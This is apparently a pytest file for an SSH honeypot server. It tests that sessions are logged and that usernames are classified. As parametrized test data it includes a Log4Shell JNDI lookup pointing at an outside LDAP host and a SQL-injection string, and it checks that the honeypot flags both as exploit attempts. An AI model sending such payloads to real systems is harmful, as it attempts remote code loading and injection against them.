import asyncio
import contextlib

import asyncssh
import pytest

from app.config import HOST_KEY_PATH
from app.limits import ConnectionLimiter
from app.ssh.ssh_server import HoneySSHServer
from app.startup import ensure_host_key
from tests.helpers import (
    COMMAND,
    EXIT_COMMAND,
    GRANTED_PASSWORD,
    LOOPBACK,
    REFUSED_PASSWORD,
    TIMEOUT,
    USERNAME,
    assert_session_logged,
    connect_ssh,
)

PROMPT_END = "$ "


@pytest.fixture
async def ssh_port(database, auth_manager, grant_on_second_attempt):
    # start_ssh_honeypot() listens on 0.0.0.0, so the test repeats its listen call on loopback.
    await ensure_host_key()
    limiter = ConnectionLimiter.from_config("SSH")
    server = await asyncssh.listen(
        host=LOOPBACK,
        port=0,
        server_factory=lambda: HoneySSHServer(auth_manager=auth_manager, limiter=limiter),
        server_host_keys=[HOST_KEY_PATH],
        encoding="utf-8",
    )
    yield server.get_port()
    await HoneySSHServer.close_all_sessions()
    server.close()
    await asyncio.wait_for(server.wait_closed(), TIMEOUT)


async def test_login_and_command_are_logged(ssh_port, database):
    with pytest.raises(asyncssh.PermissionDenied):
        await connect_ssh(ssh_port, REFUSED_PASSWORD)

    async with connect_ssh(ssh_port, GRANTED_PASSWORD) as conn:
        process = await conn.create_process(term_type="xterm")

        async def read_to_prompt():
            return await asyncio.wait_for(process.stdout.readuntil(PROMPT_END), TIMEOUT)

        assert "Welcome to Ubuntu" in await read_to_prompt()

        process.stdin.write(f"{COMMAND}\n")
        assert USERNAME in (await read_to_prompt()).splitlines()

        process.stdin.write(f"{EXIT_COMMAND}\n")
        assert "logout" in await asyncio.wait_for(process.stdout.read(), TIMEOUT)

    await assert_session_logged(database, "ssh", ssh_port)


@pytest.mark.parametrize("username, expected", [
    ("${jndi:ldap://198.51.100.7/a}", "exploit_attempt"),
    ("admin'--", "exploit_attempt"),
    ("selection", "pubkey_guess"),
])
async def test_public_key_username_is_classified(ssh_port, database, username, expected):
    with contextlib.suppress(asyncssh.PermissionDenied):
        async with asyncssh.connect(
            LOOPBACK,
            ssh_port,
            username=username,
            client_keys=[asyncssh.generate_private_key("ssh-ed25519")],
            preferred_auth="publickey",
            known_hosts=None,
            agent_path=None,
            config=None,
        ):
            pass

    rows = [row for row in await database.query_recent_logs() if row["event_type"] == "auth_attempt_pubkey"]
    assert rows
    assert {row["classification"] for row in rows} == {expected}
